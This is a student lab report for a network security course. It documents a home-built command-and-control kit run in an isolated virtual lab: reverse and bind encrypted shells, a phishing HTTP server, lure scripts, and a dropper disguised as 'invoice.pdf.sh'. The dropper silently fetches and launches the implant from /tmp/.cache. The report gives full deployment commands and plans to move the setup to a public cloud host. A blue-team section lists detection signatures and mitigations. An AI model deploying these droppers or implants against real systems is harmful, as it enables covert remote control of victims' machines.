# C2 Lab Project - Detailed Project Report

**Course:** Network Security - Red Team / Blue Team Lab  
**Environment:** Isolated Local Virtual Lab (macOS Host + 2x Kali ARM64 VMs)  
**Date:** December 2026

---

## 1. Architecture & Lab Topology

### 1.1 Network Topology

```
┌─────────────────────────────────────────────────────────────────────┐
│                      ISOLATED VIRTUAL LAB                           │
│                                                                     │
│   ┌──────────────┐         192.168.1.0/24          ┌──────────────┐ │
│   │   ATTACKER   │ ◄─────────────────────────────► │    VICTIM    │ │
│   │   (Kali)     │        Virtual Network          │   (Kali)     │ │
│   │ 192.168.1.23 │                                 │ 192.168.1.21 │ │
│   └──────────────┘                                 └──────────────┘ │
│        ▲                                                  ▲          │
│        │                                                  │          │
│   ┌────┴────┐                                       ┌────┴────┐    │
│   │  Host   │                                       │  Host   │    │
│   │ (macOS) │                                       │ (macOS) │    │
│   └─────────┘                                       └─────────┘    │
│                                                                     │
└─────────────────────────────────────────────────────────────────────┘
```

### 1.2 Component Overview

| Component | Location | Role | Port |
|-----------|----------|------|------|
| `reverse_c2/server.py` | Attacker | C2 Listener (Reverse) | 4444 |
| `reverse_c2/client.py` | Victim | C2 Agent (Reverse) | - |
| `bind_c2/victim_listener.py` | Victim | C2 Listener (Bind) | 5555 |
| `bind_c2/attacker_client.py` | Attacker | C2 Client (Bind) | - |
| `phishing/http_server.py` | Attacker | Custom HTTP Lure Delivery (param injection) | 8080 |
| `phishing/update_helper.py` | Victim | Python Lure Script | - |
| `phishing/update_helper.sh` | Victim | Bash Lure Script | - |
| `phishing/invoice.pdf.sh` | Attacker/Victim | Disguised Dropper (browser delivery) | - |

### 1.3 Data Flow Scenarios

#### Scenario 1: Reverse TCP C2
```
Victim (client.py) ──TCP:4444──► Attacker (server.py)
  1. Attacker starts server.py listening on 0.0.0.0:4444
  2. Victim runs client.py connecting to 192.168.1.23:4444
  3. Encrypted command channel established
  4. Attacker sends commands (whoami, pwd, ls, sysinfo)
  5. Victim executes and returns encrypted output
```

#### Scenario 2: Bind TCP C2
```
Attacker (attacker_client.py) ──TCP:5555──► Victim (victim_listener.py)
  1. Victim starts victim_listener.py listening on 0.0.0.0:5555
  2. Attacker runs attacker_client.py connecting to 192.168.1.21:5555
  3. Encrypted command channel established
  4. Attacker sends commands, Victim executes and returns output
```

#### Scenario 3: Phishing Initial Access
```
Victim Browser ──HTTP:8080──► Attacker (http_server.py)
       │                              │
       ▼                              ▼
  Downloads lure              Serves lure + client
  Runs lure ──► Downloads client.py ──► Connects to C2:4444
       │                              │
       └──────────────TCP:4444────────┘
  1. Attacker starts HTTP server on :8080 + C2 server on :4444
  2. Victim executes lure (update_helper.py/.sh) OR downloads invoice.pdf.sh via browser
  3. Lure downloads reverse_client.py (+ protocol.py) from HTTP server
  4. Lure executes client.py in background connecting to C2
  5. Attacker gains C2 session via reverse connection

Browser-Based Dropper (invoice.pdf.sh):
  1. Attacker: python3 -m http.server 8080 (serving ~/c2_lab with invoice.pdf.sh)
  2. Victim: Firefox → http://192.168.1.23:8080/invoice.pdf.sh → Save to ~/Downloads
  3. Victim: bash ~/Downloads/invoice.pdf.sh
     - Prints "Opening invoice.pdf..." as lure
     - Creates /tmp/.cache directory
     - Downloads protocol.py and reverse_c2/client.py to /tmp/.cache
     - Launches: PYTHONPATH="/tmp/.cache" nohup python3 /tmp/.cache/client.py --host 192.168.1.23 --port 4444 --key <KEY> > /dev/null 2>&1 &
  4. Verify on Victim: ls -la /tmp/.cache && ps aux | grep client.py
```

---

## 2. Custom Protocol Specification

### 2.1 Protocol Stack

```
┌─────────────────────────────────────┐
│         Application Commands        │  ← Plaintext: "whoami", "pwd", etc.
├─────────────────────────────────────┤
│        SecureChannel (Protocol)     │  ← Encryption + Framing
├─────────────────────────────────────┤
│              TCP Socket             │  ← Reliable byte stream
├─────────────────────────────────────┤
│              IPv4 Network           │
└─────────────────────────────────────┘
```

### 2.2 Encryption: Fernet (AES-128-CBC + HMAC-SHA256)

**Library:** `cryptography.fernet.Fernet`

- **Algorithm:** AES-128 in CBC mode with PKCS7 padding
- **Authentication:** HMAC-SHA256 (Encrypt-then-MAC)
- **Key Format:** 32-byte URL-safe base64-encoded key
- **IV:** Random 16-byte IV per encryption (included in token)

**Key Generation:**
```python
from cryptography.fernet import Fernet
key = Fernet.generate_key()  # 32-byte base64, e.g., b'HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E='
```

**Token Format (Fernet):**
```
| Version (1 byte) | Timestamp (8 bytes) | IV (16 bytes) | Ciphertext | HMAC (32 bytes) |
|       0x80       |     Unix time       |   random      |  AES-CBC   |   SHA256        |
```

### 2.3 Framing: Length-Prefixed Messages

**Format:** `[4-byte big-endian length][encrypted payload]`

```python
# Sending
encrypted = fernet.encrypt(plaintext)
length_prefix = struct.pack('!I', len(encrypted))  # Big-endian unsigned int
socket.sendall(length_prefix + encrypted)

# Receiving
length_bytes = recv_exact(socket, 4)
msg_len = struct.unpack('!I', length_bytes)[0]
encrypted = recv_exact(socket, msg_len)
plaintext = fernet.decrypt(encrypted)
```

**Constants:**
- Length prefix: 4 bytes (max message ~4 GB, but limited to 10 MB in code)
- Max message size: 10,000,000 bytes (sanity check against memory exhaustion)

### 2.4 Message Flow Examples

#### Reverse C2 - Command Execution
```
Attacker (Server)                          Victim (Client)
     │                                           │
     ├─ send("whoami") ────────────────────────► │
     │   [0x00 0x00 0x00 0x28][fernet_token]    │
     │                                           │
     │ ◄─ send("hazem") ────────────────────────┤
     │   [0x00 0x00 0x00 0x28][fernet_token]    │
     │                                           │
```

#### Bind C2 - Command Execution
```
Attacker (Client)                          Victim (Listener)
     │                                           │
     ├─ send("sysinfo") ───────────────────────► │
     │   [0x00 0x00 0x00 0xXX][fernet_token]    │
     │                                           │
     │ ◄─ send('{"hostname":...}') ─────────────┤
     │   [0x00 0x00 0x00 0xXX][fernet_token]    │
     │                                           │
```

### 2.5 Supported Commands

| Command | Description | Implementation |
|---------|-------------|----------------|
| `whoami` | Current username | `getpass.getuser()` |
| `pwd` | Current working directory | `os.getcwd()` |
| `ls [path]` | List directory | `os.listdir(path)` |
| `sysinfo` | System information | JSON with platform.* |
| `exit` | Clean disconnect | Close sockets, break loops |

---

## 3. Exact Step-by-Step Commands

### 3.1 Prerequisites Verification

```bash
# From host (macOS)
ssh attacker "hostname"
ssh victim "hostname"
# Should return: attacker / victim
```

### 3.2 Deploy Project to VMs

```bash
cd ~/Desktop/c2_lab_project
scp -r . attacker:~/c2_lab/
scp -r . victim:~/c2_lab/
```

### 3.3 Generate Shared Key (Run Once)

```bash
python3 -c "from cryptography.fernet import Fernet; print(Fernet.generate_key().decode())"
# Example output: HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E=
# SAVE THIS KEY - use for all --key arguments
```

### 3.4 Scenario 1: Reverse TCP C2 (Full Commands)

**Terminal 1 (Attacker - Capture):**
```bash
# Ensure captures directory exists
ssh attacker "mkdir -p ~/c2_lab/captures"

# Start capture (replace <SUDO_PASSWORD> with actual sudo password)
ssh attacker "echo <SUDO_PASSWORD> | sudo -S tshark -i any -f 'tcp port 4444' -w ~/c2_lab/captures/reverse_c2.pcap"
```

**Terminal 2 (Attacker - C2 Server):**
```bash
ssh attacker "cd ~/c2_lab && python3 reverse_c2/server.py --host 0.0.0.0 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

**Terminal 3 (Victim - C2 Client):**
```bash
ssh victim "cd ~/c2_lab && python3 reverse_c2/client.py --host 192.168.1.23 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

**Terminal 2 (Attacker - Interactive Commands):**
```
c2> whoami
c2> pwd
c2> ls
c2> sysinfo
c2> exit
```

**Retrieve PCAP:**
```bash
# Ctrl+C Terminal 1, then fix permissions and pull:
ssh attacker "echo <SUDO_PASSWORD> | sudo -S chmod 644 ~/c2_lab/captures/reverse_c2.pcap"
scp attacker:~/c2_lab/captures/reverse_c2.pcap ./captures/
```

### 3.5 Scenario 2: Bind TCP C2 (Full Commands)

**Terminal 1 (Victim - Capture):**
```bash
# Ensure captures directory exists
ssh victim "mkdir -p ~/c2_lab/captures"

# Start capture (replace <SUDO_PASSWORD> with actual sudo password)
ssh victim "echo <SUDO_PASSWORD> | sudo -S tshark -i any -f 'tcp port 5555' -w ~/c2_lab/captures/bind_c2.pcap"
```

**Terminal 2 (Victim - Listener):**
```bash
ssh victim "cd ~/c2_lab && python3 bind_c2/victim_listener.py --host 0.0.0.0 --port 5555 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

**Terminal 3 (Attacker - Client):**
```bash
ssh attacker "cd ~/c2_lab && python3 bind_c2/attacker_client.py --host 192.168.1.21 --port 5555 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

**Terminal 3 (Attacker - Interactive Commands):**
```
c2> whoami
c2> pwd
c2> ls
c2> sysinfo
c2> exit
```

**Retrieve PCAP:**
```bash
# Ctrl+C Terminal 1, then fix permissions and pull:
ssh victim "echo <SUDO_PASSWORD> | sudo -S chmod 644 ~/c2_lab/captures/bind_c2.pcap"
scp victim:~/c2_lab/captures/bind_c2.pcap ./captures/
```

### 3.6 Scenario 3: Phishing Simulation (Full Commands)

**Terminal 1 (Attacker - Capture):**
```bash
# Ensure captures directory exists
ssh attacker "mkdir -p ~/c2_lab/captures"

# Start capture (replace <SUDO_PASSWORD> with actual sudo password)
ssh attacker "echo <SUDO_PASSWORD> | sudo -S tshark -i any -f 'tcp port 4444 or tcp port 8080' -w ~/c2_lab/captures/phishing.pcap"
```

**Terminal 2 (Attacker - HTTP Server):**
```bash
# Option 1: Custom HTTP server with parameter injection (recommended)
ssh attacker "cd ~/c2_lab && python3 phishing/http_server.py --host 0.0.0.0 --port 8080 --c2-host 192.168.1.23 --c2-port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="

# Option 2: Simple HTTP server serving ~/c2_lab (for invoice.pdf.sh dropper)
# ssh attacker "cd ~/c2_lab && python3 -m http.server 8080"
```

**Terminal 3 (Attacker - C2 Server for Callback):**
```bash
ssh attacker "cd ~/c2_lab && python3 reverse_c2/server.py --host 0.0.0.0 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="
```

**Terminal 4 (Victim - Run Lure):**
```bash
# Option A: Using Python lure (downloads and runs client via custom HTTP server)
ssh victim "cd ~/c2_lab && python3 phishing/update_helper.py --host 192.168.1.23 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E= --http-port 8080"

# Option B: Using Bash lure (alternative, via custom HTTP server)
ssh victim "cd ~/c2_lab && chmod +x phishing/update_helper.sh && ./phishing/update_helper.sh --host 192.168.1.23 --port 4444 --key HFxIlXrVoMOAXduFIcNJPYsyg7DqRexvZnIGPYrqm2E="

# Option C: Browser-based phishing (disguised dropper invoice.pdf.sh)
# 1. Attacker: python3 -m http.server 8080 (serving ~/c2_lab with invoice.pdf.sh)
# 2. Victim: Open Firefox → http://192.168.1.23:8080/invoice.pdf.sh → Save to ~/Downloads
# 3. Victim: bash ~/Downloads/invoice.pdf.sh
#    (Prints "Opening invoice.pdf...", silently downloads protocol.py & client.py to /tmp/.cache,
#     launches client.py in background with PYTHONPATH, then exits)
# 4. Verify on Victim: ls -la /tmp/.cache && ps aux | grep client.py
```

**Terminal 3 (Attacker - Post-Callback Commands):**
```
c2> whoami
c2> pwd
c2> ls
c2> sysinfo
c2> exit
```

**Retrieve PCAP:**
```bash
# Ctrl+C Terminal 1, then fix permissions and pull:
ssh attacker "echo <SUDO_PASSWORD> | sudo -S chmod 644 ~/c2_lab/captures/phishing.pcap"
scp attacker:~/c2_lab/captures/phishing.pcap ./captures/
```

### 3.7 PCAP Analysis Commands

```bash
# View packet summary
tshark -r captures/reverse_c2.pcap

# View detailed packet structure
tshark -r captures/reverse_c2.pcap -V

# Filter for specific TCP streams
tshark -r captures/reverse_c2.pcap -Y "tcp.stream eq 0" -V

# Export TCP stream (encrypted payload)
tshark -r captures/reverse_c2.pcap -z "follow,tcp,ascii,0"
```

---

## 4. Code Structure & Key Implementation Details

### 4.1 protocol.py - SecureChannel Class

```python
class SecureChannel:
    def __init__(self, key: bytes):
        self.fernet = Fernet(key)
    
    def send(self, sock, data: bytes):
        encrypted = self.fernet.encrypt(data)
        length_prefix = struct.pack('!I', len(encrypted))
        sock.sendall(length_prefix + encrypted)
    
    def recv(self, sock) -> Optional[bytes]:
        length_bytes = self._recv_exact(sock, 4)
        msg_len = struct.unpack('!I', length_bytes)[0]
        encrypted = self._recv_exact(sock, msg_len)
        return self.fernet.decrypt(encrypted)
    
    def _recv_exact(self, sock, n: int) -> Optional[bytes]:
        data = b''
        while len(data) < n:
            chunk = sock.recv(n - len(data))
            if not chunk:
                return None if not data else data
            data += chunk
        return data
```

### 4.2 Reverse C2 - Server (Attacker)

- Binds to `--host:--port` (default 0.0.0.0:4444)
- Accepts single connection
- Interactive command loop with `input("c2> ")`
- Sends commands via `SecureChannel.send()`
- Receives responses via `SecureChannel.recv()`

### 4.3 Reverse C2 - Client (Victim)

- Connects to `--host:--port`
- Receives commands via `SecureChannel.recv()`
- Executes locally via `_execute_command()`
- Sends responses via `SecureChannel.send()`

### 4.4 Bind C2 - Listener (Victim)

- Binds to `--host:--port` (default 0.0.0.0:5555)
- Accepts single connection
- Same command execution logic as reverse client

### 4.5 Bind C2 - Client (Attacker)

- Connects to victim `--host:--port`
- Interactive command loop (same as reverse server)

### 4.6 Phishing HTTP Server

- Serves `/update_helper.py`, `/update_helper.sh`, `/reverse_client.py`
- Dynamically injects C2 parameters into lure scripts
- Runs on configurable `--port` (default 8080)

### 4.7 Phishing Lure Scripts

**Python (`update_helper.py`):**
- Uses `urllib.request.urlretrieve()` to download client
- Runs via `subprocess.Popen()` with `start_new_session=True`
- Detaches from parent process

**Bash (`update_helper.sh`):**
- Uses `curl` to download client
- Runs via `nohup python3 ... &` for background execution

**Bash (`invoice.pdf.sh`) - Browser-Based Disguised Dropper:**
- Served via `python3 -m http.server 8080` from `~/c2_lab`
- Disguised as `invoice.pdf.sh` (double extension trick)
- When executed: prints "Opening invoice.pdf..." as decoy
- Creates `/tmp/.cache` directory
- Downloads `protocol.py` and `reverse_c2/client.py` to `/tmp/.cache` via `curl`
- Launches client in background: `PYTHONPATH="/tmp/.cache" nohup python3 /tmp/.cache/client.py --host <ATTACKER_IP> --port 4444 --key <KEY> > /dev/null 2>&1 &`
- Verification: `ls -la /tmp/.cache && ps aux | grep client.py`

---

## 5. Security Considerations (Blue Team Perspective)

### 5.1 Detection Opportunities

| Indicator | Description | Detection Method |
|-----------|-------------|------------------|
| Unusual outbound TCP | Victim initiating connection to attacker | NetFlow, Zeek, firewall logs |
| Unusual inbound TCP | Attacker connecting to victim listener | Host firewall, auditd |
| HTTP to non-standard port | Phishing server on 8080 | Proxy logs, URL filtering |
| Process execution | Python/curl downloading & executing | EDR, auditd, sysmon |
| Encrypted traffic | Fernet-encrypted C2 channel | TLS inspection (N/A - custom crypto) |

### 5.2 Network Signatures

**Reverse C2:**
- Single persistent TCP connection from victim to attacker
- Regular small encrypted packets (command/response)
- Port 4444 (configurable)

**Bind C2:**
- Single TCP connection from attacker to victim
- Listener on victim port 5555 (configurable)

**Phishing (update_helper.py/.sh via custom HTTP server):**
- HTTP GET to `/update_helper.py` or `/update_helper.sh`
- Subsequent HTTP GET to `/reverse_client.py`
- Followed by TCP connection to C2 port

**Phishing (invoice.pdf.sh via python3 -m http.server):**
- HTTP GET to `/invoice.pdf.sh` (disguised as PDF)
- Subsequent HTTP GETs to `/protocol.py` and `/reverse_c2/client.py`
- Followed by TCP connection to C2 port (4444)
- Process execution: `bash ~/Downloads/invoice.pdf.sh` → background python3 client.py

### 5.3 Mitigation Strategies

1. **Network Segmentation** - Block unnecessary inter-VM communication
2. **Application Allowlisting** - Prevent unauthorized Python scripts
3. **EDR/Endpoint Monitoring** - Detect process injection, unusual child processes
4. **DNS/HTTP Filtering** - Block downloads from suspicious internal hosts
5. **Firewall Egress Rules** - Restrict outbound connections to approved destinations

---

## 6. Testing & Verification

### 6.1 Unit Tests

```bash
# Protocol tests
python3 test_protocol.py

# Reverse C2 integration test (localhost)
python3 test_reverse_c2.py
```

### 6.2 Expected Test Output

**test_protocol.py:**
```
Original: b'whoami'
Encrypted: gAAAAABl...
Decrypted: b'whoami'
Length prefix: 00000028
Total frame: 36 bytes
Server not running  # Expected if no server on localhost:4444
```

**test_reverse_c2.py:**
```
[+] Test server listening on port 4444
[+] Client connected
[+] Connection from 127.0.0.1:xxxxx
[+] Sent command: whoami
[+] Received command: whoami
[+] Sent response: hazem
[+] Response: hazem
[+] Test server done
[+] Test client done
[+] Test completed successfully
```

### 6.3 PCAP Verification

```bash
# Verify captures exist and have packets
ls -la captures/
# Should show: reverse_c2.pcap, bind_c2.pcap, phishing.pcap

# Verify packet counts
tshark -r captures/reverse_c2.pcap -q -z io,phs
```

---

## 7. Phase 2: AWS EC2 Deployment (Placeholder)

### 7.1 Planned Architecture

```
┌─────────────┐     Internet      ┌──────────────┐
│   VICTIM    │ ◄────────────────► │  EC2 C2      │
│  (Kali VM)  │   TCP 4444/5555   │  (Ubuntu)    │
└─────────────┘                   └──────────────┘
        │                                ▲
        │         HTTP 8080              │
        └────────────────────────────────┘
              Phishing HTTP Server
```

### 7.2 Deployment Steps (To Be Completed)

1. **Launch EC2 Instance**
   - AMI: Ubuntu 22.04 LTS / Kali Linux
   - Instance Type: t3.micro (free tier eligible)
   - Security Group: Inbound 4444, 5555, 8080, 22

2. **Deploy C2 Server**
   ```bash
   scp -i key.pem reverse_c2/server.py protocol.py ubuntu@<EC2_IP>:~/
   ssh -i key.pem ubuntu@<EC2_IP> "python3 server.py --host 0.0.0.0 --port 4444 --key <KEY>"
   ```

3. **Update Victim Client**
   ```bash
   # On victim VM, change --host to EC2 public IP
   python3 reverse_c2/client.py --host <EC2_PUBLIC_IP> --port 4444 --key <KEY>
   ```

4. **Deploy Phishing HTTP Server (Optional)**
   ```bash
   scp -i key.pem phishing/ ubuntu@<EC2_IP>:~/
   ssh -i key.pem ubuntu@<EC2_IP> "python3 phishing/http_server.py --host 0.0.0.0 --port 8080 --c2-host <EC2_PUBLIC_IP> --c2-port 4444 --key <KEY>"
   ```

5. **Test & Capture**
   - Use `tshark` on EC2 or victim VM
   - Verify cross-internet connectivity

### 7.3 Phase 2 Considerations

- [ ] EC2 Elastic IP for stable addressing
- [ ] Systemd service for persistent C2 server
- [ ] CloudWatch/logs for monitoring
- [ ] TLS termination proxy (nginx) for HTTP server
- [ ] Domain name + Let's Encrypt for phishing realism
- [ ] VPN/SSH tunnel for secure admin access

---

## 8. Conclusion

This project implements three core C2 paradigms in an educational context:

1. **Reverse TCP C2** - Most common in real malware (firewall-friendly outbound)
2. **Bind TCP C2** - Classic listener model (requires inbound connectivity)
3. **Phishing Initial Access** - Simulates user-driven infection chain

All components use a shared encrypted protocol (Fernet + length-prefixed framing) with no hardcoded IPs, enabling seamless transition to Phase 2 cloud deployment.

The provided PCAP captures and exact reproduction commands enable Blue Team analysis and detection rule development.

---

**End of Report**